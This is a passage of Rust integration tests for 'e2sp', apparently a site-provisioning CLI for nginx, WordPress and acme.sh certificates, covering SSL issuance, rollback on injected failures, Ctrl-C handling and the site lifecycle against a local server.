            .args(["-N", "-e"])
            .arg(format!(
                "SELECT 1 FROM mysql.db WHERE Db = '{name}' AND User = 'wordpress' AND Host = 'localhost'"
            ))
            .output()
            .unwrap();
        assert!(
            out.status.success(),
            "{}",
            String::from_utf8_lossy(&out.stderr)
        );
        !out.stdout.is_empty()
    }

    /// Cleans up an SSL test on drop (also after a panic). Built only after
    /// [`SslTestSite::assert_fresh`], so it removes only what the test made:
    /// `e2sp delete` once `delete_site` is set (after a successful spawn),
    /// then acme.sh's state dir for the domain.
    struct SslCleanup {
        site: SslTestSite,
        delete_site: bool,
    }

    impl Drop for SslCleanup {
        /// Deletes the site (if armed), then the domain's acme.sh state.
        fn drop(&mut self) {
            if self.delete_site {
                // `--force`: also clean leftovers if the config is already gone.
                let ok = cmd!()
                    .args(["delete", self.site.0, "--force"])
                    .output()
                    .map(|o| o.status.success())
                    .unwrap_or(false);
                if !ok {
                    eprintln!("cleanup failed: run `e2sp delete {}` manually", self.site.0);
                }
            }
            match std::fs::remove_dir_all(self.site.acme_dir()) {
                Err(e) if e.kind() != std::io::ErrorKind::NotFound => {
                    eprintln!(
                        "cleanup failed: remove {} manually: {e}",
                        self.site.acme_dir()
                    )
                }
                _ => {}
            }
        }
    }

    /// Fetches `https://<domain>/` from the local nginx, trusting only the
    /// certificate e2sp installed for the domain (proves nginx serves exactly
    /// that cert, for that name). Retries for up to ~5 s while the status
    /// differs from `expected` (`nginx -s reload` is asynchronous). Returns
    /// the response headers + body; panics with the last response otherwise.
    fn https_get(site: &SslTestSite, expected: u16) -> String {
        let failure = format!("https://{} never answered {expected}", site.0);
        retry_until(&failure, || {
            let out = std::process::Command::new("curl")
                .args(["-sS", "-i", "--max-time", "5", "--cacert"])
                .arg(format!("{}/fullchain.pem", site.ssl_root()))
                .arg("--resolve")
                .arg(format!("{}:443:127.0.0.1", site.0))
                .arg(format!("https://{}/", site.0))
                .output()
                .unwrap();
            let response = format!(
                "{}{}",
                String::from_utf8_lossy(&out.stdout),
                String::from_utf8_lossy(&out.stderr)
            );
            // Status line is `HTTP/<version> <code> ...` (the template enables HTTP/2).
            let status = response
                .lines()
                .next()
                .and_then(|l| l.split_whitespace().nth(1));
            if out.status.success() && status == Some(expected.to_string().as_str()) {
                Ok(response)
            } else {
                Err(response)
            }
        })
    }

    /// Asserts the spawn/update installed a working certificate: an HTTPS
    /// block in the config, key (0600) + fullchain in the SSL dir, and the
    /// domain tracked by acme.sh for renewal.
    fn assert_ssl_installed(site: &SslTestSite) {
        use std::os::unix::fs::PermissionsExt;
        let content = std::fs::read_to_string(site.conf()).unwrap();
        assert!(content.contains(HTTP_CONFIG_MARKER), "{content}");
        assert!(content.contains(HTTPS_CONFIG_MARKER), "{content}");
        let key = std::fs::metadata(format!("{}/privkey.pem", site.ssl_root())).unwrap();
        assert_eq!(key.permissions().mode() & 0o777, 0o600);
        assert!(std::path::Path::new(&format!("{}/fullchain.pem", site.ssl_root())).is_file());
        assert!(std::path::Path::new(&site.acme_conf()).is_file());
    }

    /// Whether e2sp's spawn rollback also removes the acme.sh registration
    /// (`<d>_ecc/<d>.conf`). `true` since P6.5 (before, acme.sh kept renewing
    /// the removed site); [`assert_rolled_back`] requires it to be gone.
    const ROLLBACK_REMOVES_ACME_REGISTRATION: bool = true;

    /// Asserts a failed spawn left none of e2sp's artefacts (config, site
    /// dir, SSL dir, DB) and that the acme.sh registration matches
    /// [`ROLLBACK_REMOVES_ACME_REGISTRATION`] (when removed, by
    /// `acme.sh --remove`: `<d>.conf.removed` exists).
    fn assert_rolled_back(site: &SslTestSite) {
        assert_eq!(site.site_leftovers(), Vec::<String>::new());
        let registered = std::path::Path::new(&site.acme_conf()).exists();
        assert_eq!(
            registered,
            !ROLLBACK_REMOVES_ACME_REGISTRATION,
            "acme.sh registration {} (ROLLBACK_REMOVES_ACME_REGISTRATION = {ROLLBACK_REMOVES_ACME_REGISTRATION})",
            site.acme_conf()
        );
        if ROLLBACK_REMOVES_ACME_REGISTRATION {
            // Removed by `acme.sh --remove`, not never written.
            let removed = format!("{}.removed", site.acme_conf());
            assert!(std::path::Path::new(&removed).is_file(), "{removed}");
        }
    }

    /// Runs `e2sp spawn <site> <args>` with the fake's failure mode
    /// `fail_mode`, asserts it failed with exit 1 and returns its stderr. If
    /// the spawn unexpectedly succeeds, arms `cleanup` to delete the site
    /// before panicking.
    fn spawn_expecting_failure(cleanup: &mut SslCleanup, args: &[&str], fail_mode: &str) -> String {
        let out = cmd!()
            .args(["spawn", cleanup.site.0])
            .args(args)
            .env(FAKE_ACME_FAIL_ENV, fail_mode)
            .output()
            .unwrap();
        cleanup.delete_site = out.status.success();
        assert_eq!(
            out.status.code(),
            Some(1),
            "{}",
            String::from_utf8_lossy(&out.stdout)
        );
        String::from_utf8_lossy(&out.stderr).into_owned()
    }

    /// `spawn --ssl --no-wp` serves the static index over HTTPS with the
    /// installed cert; `delete` then removes the certs and stops renewal.
    #[test]
    #[ignore]
    fn test_ssl_spawn_static_then_delete_as_root() {
        let _root = root_test_lock();
        if !fake_or_pebble_acme_or_skip("test_ssl_spawn_static_then_delete_as_root") {
            return;
        }
        let site = SslTestSite("ssl-static.e2sp.test");
        site.assert_fresh();
        let mut cleanup = SslCleanup {
            site: SslTestSite(site.0),
            delete_site: false,
        };

        let out = cmd!()
            .args(["spawn", site.0, "--ssl", "--no-wp"])
            .output()
            .unwrap();
        assert!(
            out.status.success(),
            "{}",
            String::from_utf8_lossy(&out.stderr)
        );
        cleanup.delete_site = true;
        assert_ssl_installed(&site);
        let response = https_get(&site, 200);
        assert!(response.contains(STATIC_INDEX_MARKER), "{response}");

        let deleted = cmd!().args(["delete", site.0]).output().unwrap();
        assert!(
            deleted.status.success(),
            "{}",
            String::from_utf8_lossy(&deleted.stderr)
        );
        cleanup.delete_site = false;
        assert_eq!(site.site_leftovers(), Vec::<String>::new());
        // acme.sh keeps the files but no longer renews the domain.
        assert!(!std::path::Path::new(&site.acme_conf()).exists());
        assert!(std::path::Path::new(&format!("{}.removed", site.acme_conf())).is_file());
    }

    /// `spawn --ssl` of a WordPress site: HTTPS reaches WordPress, which
    /// redirects to its (https) install wizard. Downloads wordpress.org.
    #[test]
    #[ignore]
    fn test_ssl_spawn_wordpress_as_root() {
        let _root = root_test_lock();
        if !fake_acme_or_skip("test_ssl_spawn_wordpress_as_root") {
            return;
        }
        let site = SslTestSite("ssl-wp.e2sp.test");
        site.assert_fresh();
        let mut cleanup = SslCleanup {
            site: SslTestSite(site.0),
            delete_site: false,
        };

        let out = cmd!().args(["spawn", site.0, "--ssl"]).output().unwrap();
        assert!(
            out.status.success(),
            "{}",
            String::from_utf8_lossy(&out.stderr)
        );
        cleanup.delete_site = true;
        assert_ssl_installed(&site);
        assert!(database_exists(&site.db_name()));
        let response = https_get(&site, 302);
        let location = format!("https://{}/wp-admin/install.php", site.0);
        assert!(
            response
                .to_lowercase()
                .contains(&format!("location: {location}")),
            "{response}"
        );
    }

    /// An HTTPS append that fails halfway is cut off again. The config is
    /// padded to just under the 32 KiB limit, so only the append crosses it.
    /// Same inode = the append itself undid the write; the later restore from
    /// the backup would have replaced the file.
    #[test]
    #[ignore]
    fn test_ssl_update_failed_append_is_cut_off_as_root() {
        let _root = root_test_lock();
        use std::os::unix::fs::MetadataExt;
        const LIMIT_BLOCKS: u32 = 64;
        if !fake_acme_or_skip("test_ssl_update_failed_append_is_cut_off_as_root") {
            return;
        }
        let site = SslTestSite("ssl-append.e2sp.test");
        site.assert_fresh();
        let mut cleanup = SslCleanup {
            site: SslTestSite(site.0),
            delete_site: false,
        };
        spawn_static_http_site(&site, &mut cleanup);
        let mut config = std::fs::read_to_string(site.conf()).unwrap();
        // Short comment lines: nginx rejects one longer than its 4 KiB buffer.
        let padding = "\n# padding".repeat(LIMIT_BLOCKS as usize * 512 / 10);
        let room = LIMIT_BLOCKS as usize * 512 - 100 - config.len();
        config.push_str(&padding[..room]);
        config.push('\n');
        std::fs::write(site.conf(), &config).unwrap();
        let inode = std::fs::metadata(site.conf()).unwrap().ino();

        let out = e2sp_with_file_limit(LIMIT_BLOCKS, &["update", site.0, "--ssl"]);

        let stderr = String::from_utf8_lossy(&out.stderr);
        assert_eq!(out.status.code(), Some(1), "{stderr}");
        assert!(
            stderr.contains(&format!("Cannot write to '{}'", site.conf())),
            "{stderr}"
        );
        assert_eq!(std::fs::read_to_string(site.conf()).unwrap(), config);
        assert_eq!(std::fs::metadata(site.conf()).unwrap().ino(), inode);
        assert!(!std::path::Path::new(&site.ssl_root()).exists());
        assert!(nginx_config_ok());
    }

    /// `update --ssl` turns an HTTP-only site into an HTTPS one. A second
    /// `update --ssl` is a no-op (exit 0): config, certificate and acme.sh
    /// state untouched, nothing issued. Once the block is disabled by hand it
    /// refuses (exit 1), again changing nothing.
    #[test]
    #[ignore]
    fn test_ssl_update_enables_https_as_root() {
        let _root = root_test_lock();
        if !fake_or_pebble_acme_or_skip("test_ssl_update_enables_https_as_root") {
            return;
        }
        let site = SslTestSite("ssl-update.e2sp.test");
        site.assert_fresh();
        let mut cleanup = SslCleanup {
            site: SslTestSite(site.0),
            delete_site: false,
        };

        let out = cmd!().args(["spawn", site.0, "--no-wp"]).output().unwrap();
        assert!(
            out.status.success(),
            "{}",
            String::from_utf8_lossy(&out.stderr)
        );
        cleanup.delete_site = true;
        let http_only = std::fs::read_to_string(site.conf()).unwrap();
        assert!(!http_only.contains(HTTPS_CONFIG_MARKER));
        assert!(!std::path::Path::new(&site.ssl_root()).exists());

        let updated = cmd!().args(["update", site.0, "--ssl"]).output().unwrap();
        assert!(
            updated.status.success(),
            "{}",
            String::from_utf8_lossy(&updated.stderr)
        );
        assert_ssl_installed(&site);
        let response = https_get(&site, 200);
        assert!(response.contains(STATIC_INDEX_MARKER), "{response}");

        let with_https = std::fs::read_to_string(site.conf()).unwrap();
        let cert = || std::fs::read(format!("{}/fullchain.pem", site.ssl_root())).unwrap();
        let (cert_before, acme_before) = (cert(), std::fs::read(site.acme_conf()).unwrap());
        let log = AcmeCallLog::new(&site);
        let again = cmd!()
            .args(["update", site.0, "--ssl"])
            .env(FAKE_ACME_LOG_ENV, &log.0)
            .output()
            .unwrap();
        let stdout = String::from_utf8_lossy(&again.stdout);
        let stderr = String::from_utf8_lossy(&again.stderr);
        assert_eq!(again.status.code(), Some(0), "{stdout}{stderr}");
        assert!(
            stdout.contains(&format!(
                "SSL is already enabled for site '{}'; nothing to change",
                site.0
            )),
            "{stdout}"
        );
        assert!(!stdout.contains("Nginx reloaded"), "{stdout}");
        assert!(!stderr.contains('✗') && !stderr.contains('⚠'), "{stderr}");
        assert!(!log.calls().contains("--issue"), "{}", log.calls());
        assert_eq!(std::fs::read_to_string(site.conf()).unwrap(), with_https);
        assert_eq!(cert(), cert_before);
        assert_eq!(std::fs::read(site.acme_conf()).unwrap(), acme_before);

        let disabled = disable_https_block(&site);
        let refused = cmd!().args(["update", site.0, "--ssl"]).output().unwrap();
        assert_eq!(refused.status.code(), Some(1));
        let stderr = String::from_utf8_lossy(&refused.stderr);
        assert!(stderr.contains("SSL seems to already exist"), "{stderr}");
        assert_eq!(std::fs::read_to_string(site.conf()).unwrap(), disabled);
        assert_eq!(cert(), cert_before);
    }

    /// `update --ssl` with no pause after a reload (which nginx applies in the
    /// background) is a no-op: right after `spawn --ssl`, and right after a
    /// renewal, i.e. a new certificate plus `nginx -s reload`.
    #[test]
    #[ignore]
    fn test_ssl_update_right_after_a_reload_is_a_no_op_as_root() {
        let _root = root_test_lock();
        if !fake_acme_or_skip("test_ssl_update_right_after_a_reload_is_a_no_op_as_root") {
            return;
        }
        let site = SslTestSite("ssl-reload.e2sp.test");
        site.assert_fresh();
        let mut cleanup = SslCleanup {
            site: SslTestSite(site.0),
            delete_site: false,
        };
        let out = cmd!()
            .args(["spawn", site.0, "--no-wp", "--ssl"])
            .output()
            .unwrap();
        cleanup.delete_site = true;
        assert!(out.status.success(), "{out:?}");
        assert_ssl_no_op(&site);

        for _ in 0..3 {
            install_certificate(&site, &["-days", "30"]);
            assert_ssl_no_op(&site);
        }
    }

    /// Asserts `update <site> --ssl` succeeds with nothing to change.
    fn assert_ssl_no_op(site: &SslTestSite) {
        let out = cmd!().args(["update", site.0, "--ssl"]).output().unwrap();
        let text = format!(
            "{}{}",
            String::from_utf8_lossy(&out.stdout),
            String::from_utf8_lossy(&out.stderr)
        );
        assert_eq!(out.status.code(), Some(0), "{text}");
        assert!(text.contains("nothing to change"), "{text}");
        assert!(!text.contains('✗'), "{text}");
    }

    /// Replaces the site's certificate (same key) with a self-signed one of
    /// this `validity` (`openssl req` options) and reloads nginx without
    /// waiting, like a renewal by acme.sh.
    fn install_certificate(site: &SslTestSite, validity: &[&str]) {
        let dir = site.ssl_root();
        let out = std::process::Command::new("openssl")
            .args(["req", "-x509", "-key", &format!("{dir}/privkey.pem")])
            .args(["-subj", &format!("/CN={}", site.0)])
            .args(["-out", &format!("{dir}/fullchain.pem")])
            .args(validity)
            .output()
            .unwrap();
        assert!(out.status.success(), "{out:?}");
        reload_nginx_checked();
    }

    /// Comments out every line of the site's HTTPS block (the markers stay),
    /// as an admin would to disable it, and reloads nginx. Returns the new
    /// config.
    fn disable_https_block(site: &SslTestSite) -> String {
        let config = std::fs::read_to_string(site.conf()).unwrap();
        let start = config.find(HTTPS_CONFIG_MARKER).expect("https block");
        let block: String = config[start..]
            .lines()
            .map(|line| format!("# {line}\n"))
            .collect();
        let disabled = format!("{}{block}", &config[..start]);
        std::fs::write(site.conf(), &disabled).unwrap();
        reload_nginx_checked();
        disabled
    }

    /// A failed issuance (injected `Verify error`) reverts the spawn: no
    /// config, site dir or SSL dir is left. SSL runs before WordPress, so no
    /// DB is ever created (checked anyway). Like real acme.sh, the fake has
    /// already registered the domain, so the rollback must unregister it (see
    /// [`assert_rolled_back`]).
    #[test]
    #[ignore]
    fn test_ssl_spawn_rollback_on_issue_failure_as_root() {
        let _root = root_test_lock();
        if !fake_acme_or_skip("test_ssl_spawn_rollback_on_issue_failure_as_root") {
            return;
        }
        let site = SslTestSite("ssl-fail-issue.e2sp.test");
        site.assert_fresh();
        let mut cleanup = SslCleanup {
            site: SslTestSite(site.0),
            delete_site: false,
        };

        let stderr = spawn_expecting_failure(&mut cleanup, &["--ssl"], "issue");
        assert!(stderr.contains("Domain verification failed"), "{stderr}");
        assert!(stderr.contains("reverting changes"), "{stderr}");
        assert_rolled_back(&site);
        assert!(!std::path::Path::new(&format!("{}/fullchain.cer", site.acme_dir())).exists());
    }

    /// A failed install (cert issued, then injected reload error) reverts
    /// the spawn: no config, site dir or SSL dir (with the copied key) is
    /// left. SSL runs before WordPress, so no DB is ever created (checked
    /// anyway). acme.sh registration: see [`assert_rolled_back`].
    #[test]
    #[ignore]
    fn test_ssl_spawn_rollback_on_install_failure_as_root() {
        let _root = root_test_lock();
        if !fake_acme_or_skip("test_ssl_spawn_rollback_on_install_failure_as_root") {
            return;
        }
        let site = SslTestSite("ssl-fail-install.e2sp.test");
        site.assert_fresh();
        let mut cleanup = SslCleanup {
            site: SslTestSite(site.0),
            delete_site: false,
        };

        let stderr = spawn_expecting_failure(&mut cleanup, &["--ssl"], "install");
        assert!(
            stderr.contains("Failed to install SSL certificate"),
            "{stderr}"
        );
        assert!(stderr.contains("reverting changes"), "{stderr}");
        assert_rolled_back(&site);
    }

    // ===== END P6.3 =====

    // ===== BEGIN proc-timeouts: Ctrl-C during a bounded run (Docker e2e) =====

    /// Polls `done` every 50 ms for up to `secs` seconds.
    fn poll_for(secs: u64, mut done: impl FnMut() -> bool) -> bool {
        let deadline = std::time::Instant::now() + std::time::Duration::from_secs(secs);
        while std::time::Instant::now() < deadline {
            if done() {
                return true;
            }
            std::thread::sleep(std::time::Duration::from_millis(50));
        }
        done()
    }

    /// Whether `pid` is gone or a zombie.
    fn pid_dead(pid: &str) -> bool {
        std::fs::read_to_string(format!("/proc/{pid}/stat")).map_or(true, |stat| {
            stat.rsplit_once(") ")
                .is_some_and(|(_, rest)| rest.starts_with('Z'))
        })
    }

    /// Ctrl-C (`SIGINT` to e2sp only, as the terminal does once the child
    /// leads its own group) while `acme.sh --issue` hangs on a FOREGROUND
    /// child (fake `hang` mode, like acme.sh's `curl`): e2sp kills the whole
    /// acme.sh group, then dies of `SIGINT`, as before the runner existed.
    /// No rollback on Ctrl-C (unchanged): the cleanup deletes the site.
    #[test]
    #[ignore]
    fn test_sigint_during_acme_issue_kills_its_group_as_root() {
        let _root = root_test_lock();
        if !fake_acme_or_skip("test_sigint_during_acme_issue_kills_its_group_as_root") {
            return;
        }
        let site = SslTestSite("sigint-issue.e2sp.test");
        site.assert_fresh();
        let _cleanup = SslCleanup {
            site: SslTestSite(site.0),
            delete_site: true,
        };
        let mut e2sp = RunningE2sp {
            child: std::process::Command::new(env!("CARGO_BIN_EXE_e2sp"))
                .args(["spawn", site.0, "--no-wp", "--ssl"])
                .env(FAKE_ACME_FAIL_ENV, "hang")
                .stdin(std::process::Stdio::null())
                .stdout(std::process::Stdio::null())
                .stderr(std::process::Stdio::null())
                .spawn()
                .unwrap(),
            sleep: None,
        };
        let pid_file = format!("{}/hang.pid", site.acme_dir());
        poll_for(60, || {
            std::path::Path::new(&pid_file).exists() || e2sp.child.try_wait().unwrap().is_some()
        });
        assert!(
            std::path::Path::new(&pid_file).exists(),
            "acme.sh never hung: e2sp {:?}",
            e2sp.child.try_wait()
        );
        let sleep = std::fs::read_to_string(&pid_file)
            .unwrap()
            .trim()
            .to_string();
        e2sp.sleep = sleep.parse().ok();
        assert!(!pid_dead(&sleep));

        // SAFETY: plain `kill` of our own child process.
        assert_eq!(
            unsafe { libc::kill(e2sp.child.id() as libc::pid_t, libc::SIGINT) },
            0
        );
        assert!(
            poll_for(10, || e2sp.child.try_wait().unwrap().is_some()),
            "e2sp kept running"
        );
        let status = e2sp.child.wait().unwrap();
        assert_eq!(
            std::os::unix::process::ExitStatusExt::signal(&status),
            Some(libc::SIGINT)
        );
        assert!(
            poll_for(5, || pid_dead(&sleep)),
            "acme.sh's sleep {sleep} survived Ctrl-C"
        );
        // A renewal finds what it needs: the new webroot, and a config with it.
        let conf = std::fs::read_to_string(site.acme_conf()).unwrap();
        assert!(conf.contains(&webroot_line(CHALLENGE_ROOT)), "{conf}");
        let config = std::fs::read_to_string(site.conf()).unwrap();
        assert!(config.contains(CHALLENGE_ROOT), "{config}");
    }

    /// Ctrl-C while the rollback of a failed spawn waits for a hanging
    /// `acme.sh --remove`: e2sp dies of `SIGINT` at once, the rollback neither
    /// goes on nor starts again, and the hung group is dead.
    #[test]
    #[ignore]
    fn test_sigint_during_rollback_ends_it_as_root() {
        let _root = root_test_lock();
        if !fake_acme_or_skip("test_sigint_during_rollback_ends_it_as_root") {
            return;
        }
        let site = SslTestSite("sigint-rollback.e2sp.test");
        site.assert_fresh();
        let _cleanup = SslCleanup {
            site: SslTestSite(site.0),
            delete_site: true,
        };
        let (dir, path) = urls_path_shim(
            "acme.sh",
            r#"[ "$1" = --remove ] || exec /usr/local/bin/acme.sh "$@"
dir=$(dirname "$0"); echo run >> "$dir/removals"
sh -c 'echo $$ > "$1/tmp" && mv "$1/tmp" "$1/hang.pid" && exec sleep 600' sh "$dir""#,
        );
        let mut e2sp = RunningE2sp {
            child: std::process::Command::new(env!("CARGO_BIN_EXE_e2sp"))
                .args(["spawn", site.0, "--no-wp", "--ssl"])
                .env("PATH", path)
                .env(FAKE_ACME_FAIL_ENV, "issue")
                .stdin(std::process::Stdio::null())
                .stdout(std::process::Stdio::null())
                .stderr(std::process::Stdio::null())
                .spawn()
                .unwrap(),
            sleep: None,
        };
        let pid_file = dir.path().join("hang.pid");
        assert!(poll_for(60, || pid_file.exists()), "never hung");
        let sleep = std::fs::read_to_string(&pid_file).unwrap();
        let sleep = sleep.trim();
        e2sp.sleep = sleep.parse().ok();

        // SAFETY: plain `kill` of our own child process.
        let sent = unsafe { libc::kill(e2sp.child.id() as libc::pid_t, libc::SIGINT) };
        assert_eq!(sent, 0);
        assert!(
            poll_for(10, || e2sp.child.try_wait().unwrap().is_some()),
            "e2sp kept running"
        );
        let status = e2sp.child.wait().unwrap();
        assert_eq!(
            std::os::unix::process::ExitStatusExt::signal(&status),
            Some(libc::SIGINT)
        );
        assert!(poll_for(5, || pid_dead(sleep)), "{sleep} survived Ctrl-C");
        let removals = std::fs::read_to_string(dir.path().join("removals")).unwrap();
        assert_eq!(removals, "run\n");
        // The steps after it never ran.
        assert!(std::path::Path::new(&site.conf()).exists());
        assert!(std::path::Path::new(&site.root()).exists());
    }

    /// An e2sp started by a test. Dropped (before the site cleanup, so the
    /// `delete` never races it) it kills e2sp if still running and the
    /// process group of acme.sh's `sleep` if that survived, so a failing
    /// test leaks neither.
    struct RunningE2sp {
        /// The e2sp process (not a group leader: killed alone).
        child: std::process::Child,
        /// Pid of the fake acme.sh's `sleep`, once known.
        sleep: Option<i32>,
    }

    impl Drop for RunningE2sp {
        /// Kills e2sp, then the surviving `sleep`'s group (never the test's).
        fn drop(&mut self) {
            if self.child.try_wait().ok().flatten().is_none() {
                let _ = self.child.kill();
                let _ = self.child.wait();
            }
            let Some(sleep) = self.sleep.filter(|pid| !pid_dead(&pid.to_string())) else {
                return;
            };
            // SAFETY: plain queries/signals of the acme.sh group e2sp made.
            unsafe {
                let pgid = libc::getpgid(sleep);
                if pgid > 0 && pgid != libc::getpgrp() {
                    libc::killpg(pgid, libc::SIGKILL);
                }
            }
        }
    }

    // ===== END proc-timeouts =====

    // ===== BEGIN P6.4: full site lifecycle (Docker e2e) =====
    // Self-contained block (helpers + tests): keep additions from other phases
    // outside it. Reuses `SslTestSite` (paths, leftovers, `assert_fresh`) and
    // `database_exists` from the P6.3 block. Root-only `#[ignore]` tests: run
    // them in the e2e image (docker/README.md) or on a disposable QA VM. Each
    // test uses its own `life-*.e2sp.test` domain(s), refuses to start if any
    // state of them exists, and its guards remove only what it created.
    // Requests go to the local nginx with a `Host` header (no DNS needed).

    /// Heading of e2sp's static landing page (`assets/default-index.html`).
    const STATIC_INDEX_MARKER: &str = "Welcome to Your New Site!";

    /// Feature label `e2sp list` prints for a site on the default PHP-FPM
    /// version (mirrors `DEFAULT_PHP_VERSION`, like [`DEFAULT_PHP_CLI`]).
    const DEFAULT_PHP_LABEL: &str = "php 8.5";

    /// Whether `deactivate` and `activate` refuse sites without e2sp's
    /// managed marker, as `update` does. `true` since P6.6 (before, they
    /// renamed a hand-written site's config); the unmanaged test requires
    /// refusals.
    const RENAME_REFUSES_UNMANAGED: bool = true;

    /// Whether `delete` refuses sites without e2sp's managed marker. `true`
    /// since P6.6 (before, it removed a hand-written site's config, files,
    /// SSL dir, acme.sh registration and database).
    const DELETE_REFUSES_UNMANAGED: bool = true;

    /// Whether `delete` also removes a deactivated site's
    /// `<site>.conf.deactivated`. `true` since P6.6 (before, only
    /// `<site>.conf` was removed, so a later `activate` served a site whose
    /// files and DB were gone).
    const DELETE_REMOVES_DEACTIVATED_CONF: bool = true;

    /// Runs `e2sp <args>` and returns its output.
    fn e2sp(args: &[&str]) -> std::process::Output {
        cmd!().args(args).output().unwrap()
    }

    /// Runs `e2sp <args>`, asserts it succeeded and returns its stdout.
    fn e2sp_ok(args: &[&str]) -> String {
        let out = e2sp(args);
        assert!(
            out.status.success(),
            "e2sp {args:?} failed:\n{}{}",
            String::from_utf8_lossy(&out.stdout),
            String::from_utf8_lossy(&out.stderr)
        );
        String::from_utf8_lossy(&out.stdout).into_owned()
    }

    /// Runs `e2sp <args>`, asserts it failed with exit 1 and returns stderr.
    fn e2sp_refused(args: &[&str]) -> String {
        let out = e2sp(args);
        assert_eq!(
            out.status.code(),
            Some(1),
            "e2sp {args:?}:\n{}{}",
            String::from_utf8_lossy(&out.stdout),
            String::from_utf8_lossy(&out.stderr)
        );
        String::from_utf8_lossy(&out.stderr).into_owned()
    }

    /// `GET http://127.0.0.1<path>` with `Host: <site>`, redirects not
    /// followed. Returns the status (0 if curl failed) and headers + body.
    fn http_get(site: &str, path: &str) -> (u16, String) {
        let out = std::process::Command::new("curl")
            .args(["-sS", "-i", "--max-time", "5", "-H"])
            .arg(format!("Host: {site}"))
            .arg(format!("http://127.0.0.1{path}"))
            .output()
            .unwrap();
        let response = String::from_utf8_lossy(&out.stdout).into_owned();
        // Status line is `HTTP/<version> <code> ...`.
        let status = response
            .lines()
            .next()
            .and_then(|l| l.split_whitespace().nth(1))
            .and_then(|code| code.parse().ok())
            .filter(|_| out.status.success())
            .unwrap_or(0);
        (status, response)
    }

    /// Polls `GET /` for `site` for up to ~5 s (`nginx -s reload` is
    /// asynchronous) until `accept(status, response)` holds; returns that
    /// response, or panics with the last one, describing the wait as `what`.
    fn http_until(site: &str, what: &str, accept: impl Fn(u16, &str) -> bool) -> String {
        retry_until(&format!("http://{site}/ never {what}"), || {
            let (status, response) = http_get(site, "/");
            if accept(status, &response) {
                Ok(response)
            } else {
                Err(response)
            }
        })
    }

    /// Waits until nginx serves `site`'s static landing page (200).
    fn assert_serves_static_index(site: &str) {
        http_until(site, "served the static index", |status, response| {
            status == 200 && response.contains(STATIC_INDEX_MARKER)
        });
    }

    /// Waits until nginx answers `site` with WordPress' redirect to its
    /// (http) install wizard, i.e. PHP-FPM runs the not-installed WP.
    fn assert_serves_wp_installer(site: &str) {
        let location = format!("location: http://{site}/wp-admin/install.php");
        http_until(
            site,
            "redirected to the WP installer",
            |status, response| status == 302 && response.to_lowercase().contains(&location),
        );
    }

    /// Waits until nginx no longer serves `site`'s static landing page. The
    /// request then hits the default server, which must not be an e2sp
    /// static site (true for the image and a stock Debian nginx).
    /// A real HTTP response is required, so a stopped nginx never passes.
    fn assert_static_index_not_served(site: &str) {
        http_until(site, "stopped serving the site", |status, response| {
            status != 0 && !response.contains(STATIC_INDEX_MARKER)
        });
    }

    /// Returns the `e2sp list` line for `site` (trimmed), if listed.
    fn list_line(site: &str) -> Option<String> {
        let prefix = format!("{site} - ");
        e2sp_ok(&["list"])
            .lines()
            .map(str::trim)
            .find(|line| line.starts_with(&prefix))
            .map(str::to_string)
    }

    /// Cleans up a lifecycle test site on drop (also after a panic). Built
    /// only after [`SslTestSite::assert_fresh`]: runs `e2sp delete --force`
    /// once `delete_site` is armed (after a successful spawn), then removes a
    /// `.conf.deactivated` the test itself left (e.g. a copy, or one whose
    /// delete failed; `delete` removes a managed one since P6.6).
    struct LifecycleCleanup {
        site: SslTestSite,
        delete_site: bool,
    }

    impl LifecycleCleanup {
        /// Guard for `site`; panics unless nothing of it exists yet.
        fn fresh(site: &'static str) -> Self {
            SslTestSite(site).assert_fresh();
            Self {
                site: SslTestSite(site),
                delete_site: false,
            }
        }

        /// Runs `e2sp spawn <site> <args>`, arms the delete if it succeeded
        /// (before asserting, so a half-checked spawn is still cleaned up)
        /// and returns its stdout.
        fn spawn(&mut self, args: &[&str]) -> String {
            let out = cmd!()
                .args(["spawn", self.site.0])
                .args(args)
                .output()
                .unwrap();
            self.finish_spawn(out, args)
        }

        /// [`Self::spawn`] with the process umask set to `umask` (octal).
        fn spawn_with_umask(&mut self, umask: &str, args: &[&str]) -> String {
            let out = std::process::Command::new("sh")
                .args(["-c", r#"umask "$1" && shift && exec "$@""#, "sh", umask])
                .arg(env!("CARGO_BIN_EXE_e2sp"))
                .args(["spawn", self.site.0])
                .args(args)
                .output()
                .unwrap();
            self.finish_spawn(out, args)
        }

        /// Arms the delete if the spawn `out` succeeded (before asserting),
        /// asserts success and returns its stdout.
        fn finish_spawn(&mut self, out: std::process::Output, args: &[&str]) -> String {
            self.delete_site = out.status.success();
            assert!(
                out.status.success(),
                "spawn {} {args:?} failed:\n{}{}",
                self.site.0,
                String::from_utf8_lossy(&out.stdout),
                String::from_utf8_lossy(&out.stderr)
            );
            String::from_utf8_lossy(&out.stdout).into_owned()
        }

        /// Runs `e2sp delete <site>`, asserts success and disarms the guard.
        fn delete(&mut self) {
            e2sp_ok(&["delete", self.site.0]);
            self.delete_site = false;
        }

        /// Path of `<site>.conf.deactivated` (removed by `delete` since P6.6,
        /// see [`DELETE_REMOVES_DEACTIVATED_CONF`]).
        fn deactivated_conf(&self) -> String {
            format!("{}.deactivated", self.site.conf())
        }
    }

    impl Drop for LifecycleCleanup {
        /// Deletes the site (if armed), then a leftover deactivated config.
        fn drop(&mut self) {
            // `--force`: also clean leftovers if the config is already gone.
            if self.delete_site && !e2sp(&["delete", self.site.0, "--force"]).status.success() {
                eprintln!("cleanup failed: run `e2sp delete {}` manually", self.site.0);
            }
            remove_test_path(&self.deactivated_conf());
        }
    }

    /// Runs one SQL statement through the server's client ([`db_client`]).
    fn sql_exec(sql: &str) -> bool {
        db_client()
            .args(["-e", sql])
            .status()
            .is_ok_and(|s| s.success())
    }

    /// `spawn` of a WordPress and a static site, `list` of both, `delete` of
    /// both: WP answers with its installer redirect and has its DB; the
    /// static site serves the landing page and has no DB; after `delete`
    /// neither config, directory nor DB is left and `list` omits them.
    /// Downloads wordpress.org.
    #[test]
    #[ignore]
    fn test_lifecycle_spawn_list_delete_as_root() {
        let _root = root_test_lock();
        let mut wp = LifecycleCleanup::fresh("life-wp.e2sp.test");
        let mut stat = LifecycleCleanup::fresh("life-static.e2sp.test");

        wp.spawn(&[]);
        assert!(database_exists(&wp.site.db_name()));
        assert!(std::path::Path::new(&format!("{}/wp-config.php", wp.site.root())).is_file());
        assert_serves_wp_installer(wp.site.0);

        stat.spawn(&["--no-wp"]);
        assert!(!database_exists(&stat.site.db_name()));
        assert!(!std::path::Path::new(&format!("{}/wp-config.php", stat.site.root())).exists());
        assert_serves_static_index(stat.site.0);

        assert_eq!(
            list_line(wp.site.0).as_deref(),
